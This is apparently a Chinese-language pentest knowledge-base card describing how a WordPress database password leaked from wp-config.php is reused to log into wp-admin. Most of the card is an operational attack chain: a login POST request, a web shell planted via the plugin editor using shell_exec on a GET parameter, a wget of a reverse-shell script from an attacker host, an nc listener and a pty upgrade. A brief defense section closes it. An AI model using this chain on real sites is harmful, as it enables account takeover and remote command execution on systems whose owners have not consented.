---
id: web-php-wordpress-db-password-reuse-admin-login
title: WordPress 数据库密码复用为后台管理员密码：用 wp-config.php 泄露的 DB_PASSWORD 直接登录 wp-admin
type: scenario
domain: web
path: web/php
technique: wordpress-db-password-reuse-admin-login
tags:
- wordpress
- php
- credential-reuse
- wp-config
- weak-password
- admin-login
- post-leak
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1428
  verified_at: '2026-12-20T14:29:43+08:00'
  notes: 已对照原文与截图核对：wp-config.php 截图显示 DB_USER=Admin 与被脱敏的 DB_PASSWORD；phpMyAdmin 截图显示缺少 mcrypt 扩展、使用配置文件中定义的控制用户连接失败，支持卡中表述；wpscan 枚举出 admin、DB 密码复用登录 wp-admin、Hello Dolly 插件编辑器写 shell_exec 与原文一致。未实机复现。
url: /docs/web/php/web-php-wordpress-db-password-reuse-admin-login/
draft: false
kb_aliases:
- wp-config 数据库密码复用
- DB_PASSWORD 当后台密码
- WordPress 管理员密码与数据库密码相同
- 数据库口令复用登录 wp-admin
- wp-config 泄露后登录后台
---

## 一句话结论

拿到 `wp-config.php` 里的数据库凭据（`DB_USER`/`DB_PASSWORD`）后，在枚举到管理员用户名（如 `admin`）的前提下，直接把 `DB_PASSWORD` 当作 WordPress 后台密码去登 `wp-login.php`——站点管理员常把 MySQL 口令复用到 WordPress 管理员账号；命中即获得 `wp-admin` 管理员会话，随后可经插件/主题文件编辑器写马 getshell。

## 原理

- `wp-config.php` 明文定义 `DB_USER`/`DB_PASSWORD`（以及表前缀、salt）；该文件可通过 SMB 共享、LFI、备份包、公开仓库等途径泄露。
- **口令复用**：同一台机器上的 MySQL 账号与 WordPress 管理员常由同一人设置、沿用同一个口令（或只差几个字符）；拿到前者即可直接尝试后者。
- 管理员用户名容易获得：`wpscan -e u`、作者归档页、页面正文/署名、登录报错都能枚举。
- `wp-login.php` 默认没有登录失败锁定/验证码，在线尝试成本低；命中后会话拥有 `edit_themes`/`edit_plugins` 能力。
- 当数据库端口/phpMyAdmin 不可用（本例 phpMyAdmin 缺 mcrypt 扩展、控制用户连接失败，无法用 DB 凭据榨出 UDF/INTO OUTFILE）时，“DB 密码 = 后台密码”的复用尝试就是最短的下一步。

## 触发条件

- 已知 `wp-config.php` 的 `DB_USER`/`DB_PASSWORD`（或数据库凭据）。
- 已知至少一个 WordPress 管理员用户名。
- 管理员将该口令复用为 WP 后台密码；`wp-login.php` 可访问且未做强锁定/2FA。
- 拿到的管理员会话可进入 `wp-admin`（未被 IP 白名单等拦截）。

## 利用步骤

1. 泄露 `wp-config.php`（如 Samba 匿名共享、LFI、备份）读出 `DB_USER` / `DB_PASSWORD`。
2. `wpscan --url http://target -e u` 枚举用户名（得到 `admin`）。
3. 直接用 DB 密码尝试 WordPress 后台：`POST /wp-login.php` `log=admin&pwd=<DB_PASSWORD>`。
4. 登录成功进入 `wp-admin` 仪表盘。
5. 打开“插件 → 插件文件编辑器”，选 Hello Dolly（`hello.php`），把输出歌词处改为 `$lyrics = "<pre>".shell_exec($_GET['cmd'])."</pre>";` 保存；`hello.php` 在后台页加载，访问 `/wp-admin/index.php?cmd=id` 即回显命令。
6. 通过 `?cmd=wget <url>` 把反弹脚本下载到 web 目录并访问，攻击机 `nc -lnvp` 接收；无 TTY 时 `python3 -c 'import pty; pty.spawn("/bin/bash")'` 升级。

## PoC

```http
POST /wp-login.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

log=admin&pwd=<DB_PASSWORD>&wp-submit=Log+In&redirect_to=%2Fwp-admin%2F&testcookie=1
```

插件 Hello Dolly 里插入（后台页加载该文件即执行）：

```php
$lyrics = "<pre>".shell_exec($_GET['cmd'])."</pre>";
return wptexturize($lyrics);
```

```http
GET /wp-admin/index.php?cmd=wget%20http://attacker/rev.php HTTP/1.1
Host: target
```

## 变体与关联

- **同为“拿到 DB 凭据后接管后台”的另一路线**：[[web-php-wordpress-db-hash-update-plugin-credential-harvest]]（直接改 `wp_users` 里的密码哈希，不依赖口令复用）与 [[web-php-wordpress-backup-sql-phpass-credential]]（旧库备份 + phpass 破解后复用）。
- **泄露来源**：[[pentest-initial-access-samba-anonymous-webroot-share-credential-harvest]]（SMB 共享读 wp-config）。
- **后续**：[[web-php-wordpress-admin-weak-password-theme-editor-rce]]（后台 → 文件编辑器写马）。
- **边界**：DB 密码与后台密码不同则需走哈希改写/破解；有 2FA 或登录锁定会阻断在线尝试；`DISALLOW_FILE_EDIT` 打开时改用插件上传/恶意插件路线。

## 检测与防御

- 口令卫生：数据库口令与后台管理员口令不要复用；强口令 + 2FA + 登录失败锁定/验证码；限制 `wp-admin` 来源 IP。
- 保护 `wp-config.php`：文件权限收紧、禁止 Web 直接访问、不把 webroot 挂成 SMB 共享；清理遗留密码文件。
- 审计：监控 `wp-admin` 登录来源与失败次数；设置 `define('DISALLOW_FILE_EDIT', true)`；对 `wp-content/plugins|themes` 做文件完整性监控。
